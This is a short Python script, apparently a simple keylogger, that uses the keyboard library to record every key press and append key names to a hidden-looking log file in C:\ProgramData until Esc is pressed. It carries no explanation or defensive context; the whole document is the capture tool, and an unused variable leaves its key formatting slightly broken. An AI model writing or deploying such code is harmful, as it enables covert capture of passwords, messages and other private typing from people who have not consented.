import keyboard

def record(key):
    if len(key) > 1:
        tecla = f"[{key}]"

    with open(r"C:\ProgramData\logsX.txt", "a") as f:
        f.write(key + "\n")

keyboard.on_press(lambda e: record(e.name))
keyboard.wait('esc')